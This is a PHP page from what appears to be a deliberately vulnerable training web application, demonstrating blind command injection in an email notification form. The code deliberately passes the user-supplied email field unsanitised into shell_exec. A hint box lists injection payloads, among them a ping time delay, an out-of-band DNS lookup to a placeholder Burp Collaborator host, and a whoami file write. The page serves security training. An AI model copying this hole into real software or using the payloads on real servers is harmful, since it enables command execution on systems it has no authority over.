<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'Blind CMDi';
include '../includes/header.php';
$msg='';
if($_SERVER['REQUEST_METHOD']==='POST'){
    $email=$_POST['email']??'';
    // Blind CMDi - output not shown
    $cmd="mail -s 'Test' $email < /dev/null";
    @shell_exec($cmd.' 2>&1');
    $msg="Email notification sent (if server supports it)";
    siem_log($conn,'CRITICAL','CMDI_BLIND',"Blind CMDi: $email",$cmd);
}
?>
<div class="container">
<div class="page-title">💻 Blind Command Injection</div>
<div class="page-desc">ID: cmdi-03 | CRITICAL — Output not shown, detect via time delay or OOB</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">📧 Email Notification (Vulnerable)</div>
  <?php if($msg): ?><div class="alert alert-success"><?php echo $msg; ?></div><?php endif; ?>
  <form method="POST">
    <div class="form-group"><label>Email Address</label><input type="text" name="email" value="<?php echo htmlspecialchars($_POST['email']??''); ?>" placeholder="user@example.com"></div>
    <button type="submit" class="btn btn-danger">Send</button>
  </form>
</div>
<div class="card">
  <div class="card-title">💡 Blind CMDi Detection</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Detection Methods</div>
  Time delay: <code>email@test.com; ping -c 10 127.0.0.1</code><br>
  OOB DNS: <code>email@test.com; nslookup YOUR.burpcollaborator.net</code><br>
  Write file: <code>email@test.com; whoami > /tmp/out.txt</code><br>
  Burp Collaborator: Use for OOB data exfil
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
